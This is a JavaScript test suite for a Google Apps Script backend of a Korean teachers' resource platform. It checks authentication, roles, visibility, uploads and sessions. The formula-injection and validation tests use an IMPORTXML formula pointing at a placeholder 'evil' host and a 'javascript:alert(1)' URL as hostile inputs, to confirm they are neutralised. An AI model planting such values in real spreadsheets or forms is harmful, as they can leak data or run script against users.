// 백엔드 로직 테스트: node --test tests/
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const { createContext } = require('./gas-mock');

const future = Math.floor(Date.now() / 1000) + 3600;
const claims = (sub, email, extra = {}) => ({ aud: 'test-client', iss: 'https://accounts.google.com', exp: String(future), email_verified: 'true', sub, email, name: email.split('@')[0], ...extra });
const TOKENS = {
  admin: claims('s-admin', 'admin@example.com'),
  member: claims('s-member', 'teacher@school.kr'),
  member2: claims('s-member2', 'other@school.kr'),
  editor: claims('s-editor', 'editor@school.kr'),
  wrongAud: claims('s-x', 'x@example.com', { aud: 'someone-else' }),
  expired: claims('s-y', 'y@example.com', { exp: '1000' }),
  unverified: claims('s-z', 'z@example.com', { email_verified: 'false' })
};

function setup(join = true) {
  const g = createContext({ tokens: TOKENS });
  g.run('setup()');
  let n = 0;
  g.apply = (tok, over = {}) => g.post({ action: 'register', idToken: tok, payload: { displayName: TOKENS[tok].name, school: '한빛중학교', region: '서울', schoolLevel: '중학교', subject: '과학', position: '수석교사', consent: true, ...over } });
  if (join) ['member', 'member2', 'editor'].forEach((t) => g.apply(t));
  g.call = (tok, action, payload = {}, requestId) => g.post({ action, idToken: tok, requestId: requestId || 'req-' + (++n) + '-xxxxxxxx', payload });
  return g;
}
const basePost = (over = {}) => ({ title: '질문 중심 수업', categoryId: 'lessons.inquiry', type: 'case', summary: '요약', body: '## 본문', region: '서울', schoolLevel: '중학교', subject: '과학', tags: ['질문', '탐구'], visibility: 'public', status: 'published', resource: { sourceOrg: '', sourceUrl: 'https://example.org/a', year: '2026', issuedAt: '2026-03-02', verifiedAt: '2026-12-01', license: 'CC BY-NC', revision: '', status: 'current' }, ...over });

test('setup은 데이터를 지우지 않고 여러 번 실행해도 머리글·설정이 중복되지 않는다', () => {
  const g = setup();
  g.sheets.Settings.data.push(["'appName", 'x', '']); // 이미 있는 키를 흉내
  const before = g.sheets.Settings.data.length;
  g.run('setup()');
  assert.equal(g.sheets.Settings.data.length, before);
  assert.deepEqual(g.sheets.Posts.data[0].slice(0, 3), ['id', 'categoryId', 'type']);
  assert.equal(g.sheets.Posts.data[0].length, new Set(g.sheets.Posts.data[0]).size);
  assert.ok(g.sheets.Categories.data.length > 50);
});

test('공개 조회: health, getSettings, 잘못된 action', () => {
  const g = setup();
  assert.equal(g.get({ action: 'health' }).ok, true);
  assert.equal(g.get({ action: 'getSettings' }).data.appName, '대한민국 수석교사');
  const bad = g.get({ action: 'dropAll' });
  assert.equal(bad.ok, false); assert.equal(bad.error.code, 'BAD_REQUEST');
});

test('토큰 검증: 없음·대상 불일치·만료·미인증 이메일은 거부', () => {
  const g = setup();
  for (const t of ['', 'nonexistent', 'wrongAud', 'expired', 'unverified']) {
    const r = g.call(t, 'me');
    assert.equal(r.ok, false, t); assert.equal(r.error.code, 'UNAUTHENTICATED', t);
  }
});

test('역할: 총괄 관리자 지정, 신규 회원은 승인 대기, 승인 전 권한 없음', () => {
  const g = setup();
  assert.deepEqual([g.call('admin', 'me').data.role, g.call('admin', 'me').data.status], ['super_admin', 'active']);
  const m = g.call('member', 'me').data;
  assert.deepEqual([m.role, m.status], ['member', 'pending']);
  assert.equal(g.call('member', 'adminDashboard').error.code, 'FORBIDDEN');
  assert.equal(g.call('member', 'submitPost', basePost({ status: 'draft' })).error.code, 'FORBIDDEN');
  assert.equal(g.call('member', 'manageUsers', { op: 'list' }).error.code, 'FORBIDDEN');
  // 이메일 도메인만으로 권한이 생기지 않음
  assert.equal(g.call('editor', 'me').data.role, 'member');
});

test('게시·공개 조회·공개 필드 분리·수식 주입 방지', () => {
  const g = setup();
  const r = g.call('admin', 'submitPost', basePost({ title: '=IMPORTXML("http://evil","//a")', summary: '+SUM(1)' }));
  assert.equal(r.ok, true, JSON.stringify(r));
  const row = g.sheets.Posts.data[1];
  assert.ok(row.every((c) => !(c && c.FORMULA)), '수식으로 저장되면 안 됨');
  assert.equal(row[3], '=IMPORTXML("http://evil","//a")');
  const list = g.get({ action: 'listPosts', section: 'lessons' }).data;
  assert.equal(list.total, 1);
  const item = list.items[0];
  assert.equal(item.body, undefined, '목록에는 본문이 없음');
  for (const k of ['authorId', 'reviewNote', 'deletedAt', 'attachmentIds']) assert.equal(item[k], undefined, k);
  assert.equal(item.resource.issuedAt, '2026-03-02', '날짜가 Date로 바뀌지 않고 텍스트로 유지');
  const detail = g.get({ action: 'getPost', id: r.data.id }).data;
  assert.equal(detail.post.body, '## 본문');
  assert.deepEqual(detail.post.tags, ['질문', '탐구']);
  // 필터
  assert.equal(g.get({ action: 'listPosts', region: '부산' }).data.total, 0);
  assert.equal(g.get({ action: 'listPosts', year: '2026', tag: '질문' }).data.total, 1);
  assert.equal(g.get({ action: 'search', q: 'IMPORTXML' }).data.total, 1);
  assert.equal(g.get({ action: 'search', q: '' }).error.code, 'BAD_REQUEST');
});

test('비공개·임시저장·삭제 자료는 공개 API에 나오지 않음, 논리 삭제는 행을 남김', () => {
  const g = setup();
  const a = g.call('admin', 'submitPost', basePost({ visibility: 'private' })).data;
  const b = g.call('admin', 'submitPost', basePost({ status: 'draft' })).data;
  const c = g.call('admin', 'submitPost', basePost()).data;
  assert.equal(g.get({ action: 'listPosts' }).data.total, 1);
  for (const id of [a.id, b.id]) assert.equal(g.get({ action: 'getPost', id }).error.code, 'NOT_FOUND');
  assert.equal(g.call('admin', 'deletePost', { id: c.id }).ok, true);
  assert.equal(g.get({ action: 'getPost', id: c.id }).error.code, 'NOT_FOUND');
  assert.equal(g.sheets.Posts.data.length, 4, '행은 남아 있음');
  assert.equal(g.call('admin', 'adminListPosts', {}).data.total, 2);
});

test('동시 편집 충돌(CONFLICT)과 버전 증가', () => {
  const g = setup();
  const p = g.call('admin', 'submitPost', basePost()).data;
  assert.equal(g.call('admin', 'updatePost', basePost({ id: p.id, baseVersion: 1, title: '수정1' })).data.version, 2);
  const stale = g.call('admin', 'updatePost', basePost({ id: p.id, baseVersion: 1, title: '늦은 수정' }));
  assert.equal(stale.error.code, 'CONFLICT');
  assert.equal(g.get({ action: 'getPost', id: p.id }).data.post.title, '수정1');
});

test('같은 requestId 재전송은 한 번만 저장', () => {
  const g = setup();
  const a = g.call('admin', 'submitPost', basePost(), 'same-request-0001');
  const b = g.call('admin', 'submitPost', basePost(), 'same-request-0001');
  assert.equal(a.data.id, b.data.id);
  assert.equal(g.sheets.Posts.data.length, 2);
});

test('승인 회원: 제출만 가능, 게시·추천 불가, 남의 글 수정 불가, 편집 관리자는 회원 관리 불가', () => {
  const g = setup();
  const uid = g.call('member', 'me').data.id;
  g.call('member2', 'me');
  const editorId = g.call('editor', 'me').data.id;
  assert.equal(g.call('admin', 'manageUsers', { op: 'setStatus', id: uid, value: 'active' }).ok, true);
  assert.equal(g.call('admin', 'manageUsers', { op: 'setRole', id: editorId, value: 'editor' }).ok, true);
  assert.equal(g.call('admin', 'manageUsers', { op: 'setStatus', id: editorId, value: 'active' }).ok, true);
  assert.equal(g.call('admin', 'manageUsers', { op: 'setRole', id: g.call('admin', 'me').data.id, value: 'member' }).error.code, 'FORBIDDEN', '자기 강등 금지');

  assert.equal(g.call('member', 'submitPost', basePost({ status: 'published' })).error.code, 'FORBIDDEN');
  const mine = g.call('member', 'submitPost', basePost({ status: 'submitted', featured: true })).data;
  assert.equal(g.call('admin', 'adminGetPost', { id: mine.id }).data.featured, false, '회원은 추천 지정 불가');
  assert.equal(g.get({ action: 'getPost', id: mine.id }).error.code, 'NOT_FOUND', '심사 전 비공개');
  assert.equal(g.call('member', 'updatePost', basePost({ id: mine.id, baseVersion: 1, status: 'draft' })).error.code, 'FORBIDDEN', '제출 후에는 수정 불가');

  const adminPost = g.call('admin', 'submitPost', basePost({ status: 'draft' })).data;
  assert.equal(g.call('member', 'adminGetPost', { id: adminPost.id }).error.code, 'FORBIDDEN');
  assert.equal(g.call('member', 'deletePost', { id: adminPost.id }).error.code, 'FORBIDDEN');
  assert.equal(g.call('member', 'adminListPosts', {}).data.total, 1, '회원은 자기 글만');

  assert.equal(g.call('editor', 'reviewPost', { id: mine.id, status: 'rejected' }).error.code, 'VALIDATION', '반려 사유 필수');
  assert.equal(g.call('editor', 'reviewPost', { id: mine.id, status: 'rejected', note: '출처 보완' }).ok, true);
  assert.equal(g.call('member', 'updatePost', basePost({ id: mine.id, baseVersion: 2, status: 'submitted' })).ok, true, '반려 후 재제출 가능');
  assert.equal(g.call('editor', 'reviewPost', { id: mine.id, status: 'published' }).ok, true);
  assert.equal(g.get({ action: 'getPost', id: mine.id }).ok, true);
  assert.equal(g.call('editor', 'manageUsers', { op: 'list' }).error.code, 'FORBIDDEN');
  assert.equal(g.call('editor', 'updateSettings', { appName: 'x' }).error.code, 'FORBIDDEN');

  g.call('admin', 'manageUsers', { op: 'setStatus', id: uid, value: 'suspended' });
  assert.equal(g.call('member', 'submitPost', basePost({ status: 'draft' })).error.code, 'FORBIDDEN', '정지 계정');
});

test('입력 검증: 분류·URL·연도·길이', () => {
  const g = setup();
  assert.equal(g.call('admin', 'submitPost', basePost({ categoryId: 'nope.x' })).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'submitPost', basePost({ resource: { sourceUrl: 'javascript:alert(1)' } })).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'submitPost', basePost({ resource: { year: '26' } })).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'submitPost', basePost({ title: 'x'.repeat(201) })).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'submitPost', basePost({ title: '' })).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'submitPost', basePost({ region: '평양' })).error.code, 'VALIDATION');
});

test('파일 업로드: 형식·크기 검증, 공개/비공개 링크 구분', () => {
  const g = setup();
  const b64 = Buffer.from('%PDF-1.4 test').toString('base64');
  assert.equal(g.call('admin', 'uploadFile', { name: 'run.exe', mimeType: 'application/x-msdownload', base64: b64 }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'uploadFile', { name: 'a.pdf', mimeType: 'image/png', base64: b64 }).error.code, 'VALIDATION');
  const big = 'A'.repeat(14 * 1024 * 1024);
  assert.equal(g.call('admin', 'uploadFile', { name: 'big.pdf', mimeType: 'application/pdf', base64: big }).error.code, 'VALIDATION');
  const pub = g.call('admin', 'uploadFile', { name: '지도안.pdf', mimeType: 'application/pdf', base64: b64 }).data;
  const priv = g.call('admin', 'uploadFile', { name: '명단.pdf', mimeType: 'application/pdf', base64: b64, visibility: 'private' }).data;
  assert.equal(g.files[0].sharing, 'link'); assert.equal(g.files[1].sharing, null);
  const p = g.call('admin', 'submitPost', basePost({ attachmentIds: [pub.id, priv.id] })).data;
  const att = g.get({ action: 'getPost', id: p.id }).data.post.attachments;
  assert.deepEqual(att.map((a) => a.name), ['지도안.pdf'], '비공개 파일은 공개 응답에서 제외');
  // 다른 회원은 남의 파일 첨부 불가
  const uid = g.call('member', 'me').data.id;
  g.call('admin', 'manageUsers', { op: 'setStatus', id: uid, value: 'active' });
  assert.equal(g.call('member', 'submitPost', basePost({ status: 'draft', attachmentIds: [pub.id] })).error.code, 'FORBIDDEN');
});

test('일정·통계: 날짜는 텍스트 유지, 출처 없는 통계 거부, 공개 목록', () => {
  const g = setup();
  assert.equal(g.call('admin', 'saveEvent', { title: '연수', startAt: '2099-01-05', endAt: '2099-01-04' }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'saveEvent', { title: '연수', startAt: '2099-01-05', link: 'ftp://x' }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'saveEvent', { title: '수업 나눔 연수', startAt: '2099-01-05', region: '대전' }).ok, true);
  assert.equal(g.call('admin', 'saveEvent', { title: '지난 연수', startAt: '2000-01-05' }).ok, true);
  const ev = g.get({ action: 'listEvents' }).data;
  assert.equal(ev.total, 1); assert.equal(ev.items[0].startAt, '2099-01-05');
  assert.equal(g.call('admin', 'saveStatistic', { year: '2026', region: '서울', count: '10' }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'saveStatistic', { year: '2026', region: '서울', count: '10', sourceUrl: 'https://example.go.kr', verifiedAt: '2026-12-01' }).ok, true);
  assert.equal(g.get({ action: 'listStatistics' }).data.items[0].count, 10);
});

test('공개 캐시는 쓰기 후 갱신되고, 설정 변경이 반영된다', () => {
  const g = setup();
  assert.equal(g.get({ action: 'listPosts' }).data.total, 0);
  g.call('admin', 'submitPost', basePost());
  assert.equal(g.get({ action: 'listPosts' }).data.total, 1, '쓰기 후 캐시 무효화');
  assert.equal(g.call('admin', 'updateSettings', { appName: '수석교사 플랫폼', contact: 'bad' }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'updateSettings', { appName: '수석교사 플랫폼', contact: 'hello@example.org', description: '' }).ok, true);
  assert.equal(g.get({ action: 'getSettings' }).data.appName, '수석교사 플랫폼');
});

test('감사 로그 기록과 내부 오류 메시지 숨김', () => {
  const g = setup();
  g.call('admin', 'submitPost', basePost());
  const logs = g.call('admin', 'listAuditLogs', {}).data.items.map((l) => l.action);
  assert.ok(logs.includes('post.create') && logs.includes('user.register'));
  g.run('PUBLIC_ACTIONS.boom = function () { throw new Error("secret stack detail"); }');
  const r = g.get({ action: 'boom' });
  assert.equal(r.error.code, 'INTERNAL');
  assert.ok(!r.error.message.includes('secret'));
});

test('프로필은 동의한 활성 회원만 공개', () => {
  const g = setup();
  const uid = g.call('member', 'me').data.id;
  g.call('admin', 'manageUsers', { op: 'setStatus', id: uid, value: 'active' });
  assert.equal(g.call('member', 'updateProfile', { displayName: '김교사', visibility: 'public' }).error.code, 'VALIDATION');
  assert.equal(g.call('member', 'updateProfile', { displayName: '김교사', region: '서울', visibility: 'public', consent: true }).ok, true);
  const items = g.get({ action: 'listProfiles' }).data.items;
  assert.equal(items.length, 1); assert.equal(items[0].userId, undefined);
  assert.equal(g.call('member', 'submitConsultation', { category: '수업', subject: '발문', message: '상담 내용' }).ok, true);
  assert.equal(JSON.stringify(g.get({ action: 'listPosts' })).includes('상담 내용'), false);
});

test('비밀번호 로그인: Settings!adminPassword 로 세션 발급·검증·잠금·비밀번호 비노출', () => {
  const g = setup();
  // 비밀번호 미설정
  assert.equal(g.post({ action: 'adminLogin', payload: { password: 'x' } }).error.code, 'NOT_CONFIGURED');
  g.sheets.Settings.data.push(['adminPassword', 1234, '']); // 시트에 숫자로 입력해도 동작
  assert.equal(g.post({ action: 'adminLogin', payload: { password: '' } }).error.code, 'VALIDATION');
  assert.equal(g.post({ action: 'adminLogin', payload: { password: 'wrong' } }).error.code, 'UNAUTHENTICATED');
  const r = g.post({ action: 'adminLogin', payload: { password: '1234' } });
  assert.equal(r.ok, true);
  assert.match(r.data.token, /^sess\./);
  assert.equal(r.data.user.role, 'super_admin');
  // 세션으로 관리 기능 사용
  assert.equal(g.call(r.data.token, 'me').data.role, 'super_admin');
  assert.equal(g.call(r.data.token, 'adminDashboard').ok, true);
  assert.equal(g.call('sess.forged', 'me').error.code, 'UNAUTHENTICATED');
  // 공개·관리자 설정 응답에 비밀번호가 나오지 않음
  assert.equal(JSON.stringify(g.get({ action: 'getSettings' })).includes('1234'), false);
  assert.equal(JSON.stringify(g.call(r.data.token, 'getAdminSettings')).includes('1234'), false);
  // 비밀번호를 바꾸면 기존 세션 무효
  g.sheets.Settings.data.find((row) => row[0] === 'adminPassword')[1] = 'new-pass';
  assert.equal(g.call(r.data.token, 'me').error.code, 'UNAUTHENTICATED');
  // 로그아웃
  const r2 = g.post({ action: 'adminLogin', payload: { password: 'new-pass' } });
  assert.equal(g.post({ action: 'logout', idToken: r2.data.token }).ok, true);
  assert.equal(g.call(r2.data.token, 'me').error.code, 'UNAUTHENTICATED');
  // 연속 실패 잠금
  for (let i = 0; i < 10; i++) g.post({ action: 'adminLogin', payload: { password: 'bad' } });
  assert.equal(g.post({ action: 'adminLogin', payload: { password: 'new-pass' } }).error.code, 'LOCKED');
});

test('회원가입: 미가입자는 저장하지 않고, 신청서 제출 뒤 승인 대기 → 승인 → 탈퇴', () => {
  const g = setup(false);
  const first = g.post({ action: 'memberLogin', idToken: 'member' });
  assert.deepEqual(first.data, { registered: false, email: 'teacher@school.kr', name: 'teacher' });
  assert.equal(g.sheets.Users.data.length, 1, '로그인만으로는 개인정보를 저장하지 않음');
  assert.equal(g.call('member', 'me').error.code, 'NOT_REGISTERED');
  assert.equal(g.apply('member', { consent: false }).error.code, 'VALIDATION');
  assert.equal(g.apply('member', { school: '' }).error.code, 'VALIDATION');
  assert.equal(g.apply('member', { position: '총괄 관리자' }).error.code, 'VALIDATION');
  for (const t of ['', 'wrongAud', 'expired']) assert.equal(g.post({ action: 'register', idToken: t, payload: { consent: true } }).error.code, 'UNAUTHENTICATED');
  const r = g.apply('member', { role: 'super_admin', status: 'active' });
  assert.deepEqual([r.data.user.role, r.data.user.status, r.data.user.school], ['member', 'pending', '한빛중학교'], '역할·상태는 신청서로 바꿀 수 없음');
  g.apply('member');
  assert.equal(g.sheets.Users.data.length, 2, '두 번 신청해도 한 명');
  const tok = r.data.token;
  assert.equal(g.call(tok, 'memberGetPost', { id: 'x' }).error.code, 'FORBIDDEN', '승인 전');
  g.call('admin', 'manageUsers', { op: 'setStatus', id: r.data.user.id, value: 'active' });
  assert.equal(g.call(tok, 'me').data.status, 'active', '다시 로그인하지 않아도 승인이 반영됨');
  assert.equal(g.call(tok, 'updateMe', { displayName: '김수석', school: '새빛고', region: '부산', schoolLevel: '고등학교', subject: '', position: '교사', role: 'editor' }).data.school, '새빛고');
  assert.equal(g.call(tok, 'me').data.role, 'member');
  assert.equal(g.call(tok, 'updateMe', { displayName: '김수석', school: '새빛초', region: '부산', schoolLevel: '초등학교', subject: '초등', position: '교사' }).data.subject, '초등');
  assert.equal(g.call(tok, 'withdraw').ok, true);
  assert.equal(JSON.stringify(g.sheets.Users.data).includes('teacher@school.kr'), false, '탈퇴하면 회원 행이 지워짐');
  assert.equal(g.call(tok, 'me').error.code, 'UNAUTHENTICATED');
});

test('예전 Users 시트에 새 칸이 없어도 가입할 때 머리글을 덧붙인다', () => {
  const g = setup(false);
  g.sheets.Users.data[0].splice(8);
  assert.equal(g.apply('member').data.user.school, '한빛중학교');
  assert.equal(g.call('admin', 'manageUsers', { op: 'list' }).data.items.find((u) => u.email === 'teacher@school.kr').school, '한빛중학교');
});

test('회원 전용 글: 비회원에게 본문·출처·첨부가 새지 않고, 승인 회원만 열람·내려받기', () => {
  const g = setup();
  const up = (visibility) => g.call('admin', 'uploadFile', { name: '지도안.pdf', mimeType: 'application/pdf', base64: Buffer.from('PDF').toString('base64'), visibility }).data;
  const f = up('public'), secret = up('private');
  assert.equal(g.files[0].sharing, 'link');
  const id = g.call('admin', 'submitPost', basePost({ title: '회원 글', body: '비밀본문낱말', visibility: 'members', attachmentIds: [f.id, secret.id] })).data.id;
  assert.equal(g.files[0].sharing, 'private', '링크 공유가 해제됨');
  for (const r of [g.get({ action: 'getPost', id }), g.get({ action: 'listPosts' }), g.get({ action: 'search', q: '회원 글' })]) {
    const t = JSON.stringify(r);
    assert.equal(r.ok, true);
    for (const w of ['비밀본문낱말', 'example.org', '지도안', 'drive.google']) assert.equal(t.includes(w), false, w);
  }
  const pub = g.get({ action: 'getPost', id }).data.post;
  assert.deepEqual([pub.locked, pub.title, pub.summary], [true, '회원 글', '요약']);
  assert.equal(g.get({ action: 'search', q: '비밀본문낱말' }).data.total, 0, '본문 낱말로 존재를 확인할 수 없음');
  assert.equal(g.call('member', 'memberGetPost', { id }).error.code, 'FORBIDDEN');
  assert.equal(g.call('member', 'memberGetFile', { postId: id, fileId: f.id }).error.code, 'FORBIDDEN');
  g.call('admin', 'manageUsers', { op: 'setStatus', id: g.call('member', 'me').data.id, value: 'active' });
  const full = g.call('member', 'memberGetPost', { id }).data.post;
  assert.equal(full.body, '비밀본문낱말'); assert.equal(full.locked, undefined);
  assert.deepEqual(full.attachments.map((a) => a.id), [f.id], '비공개 파일은 회원에게도 숨김');
  assert.equal(Buffer.from(g.call('member', 'memberGetFile', { postId: id, fileId: f.id }).data.base64, 'base64').toString(), 'PDF');
  assert.equal(g.call('member', 'memberGetFile', { postId: id, fileId: secret.id }).error.code, 'NOT_FOUND');
  // 전체 공개로 바꾸면 링크 공유가 다시 켜짐
  assert.equal(g.call('admin', 'updatePost', basePost({ id, baseVersion: 1, title: '회원 글', attachmentIds: [f.id, secret.id] })).ok, true);
  assert.equal(g.files[0].sharing, 'link');
  assert.equal(g.get({ action: 'getPost', id }).data.post.attachments.length, 1);
});

test('페이지 문구: 관리자만 고치고, 공개 설정으로 내려오며, 비우면 원래대로', () => {
  const g = setup();
  g.ctx.SpreadsheetApp.getActiveSpreadsheet(); delete g.sheets.Texts; // 예전 스프레드시트처럼 시트가 없는 상태
  assert.deepEqual(g.get({ action: 'getSettings' }).data.texts, {});
  assert.equal(g.call('member', 'updateTexts', { items: { 'index.abc': 'x' } }).error.code, 'FORBIDDEN');
  assert.equal(g.call('admin', 'updateTexts', { items: { 'adminPassword': 'x' } }).error.code, 'VALIDATION');
  assert.equal(g.call('admin', 'updateTexts', { items: { 'index.abc': '=1+1', 'about.k9-2': '새 글' } }).ok, true);
  assert.deepEqual(g.get({ action: 'getSettings' }).data.texts, { 'index.abc': '=1+1', 'about.k9-2': '새 글' });
  g.call('admin', 'updateTexts', { items: { 'index.abc': '' } });
  assert.deepEqual(g.get({ action: 'getSettings' }).data.texts, { 'about.k9-2': '새 글' });
});
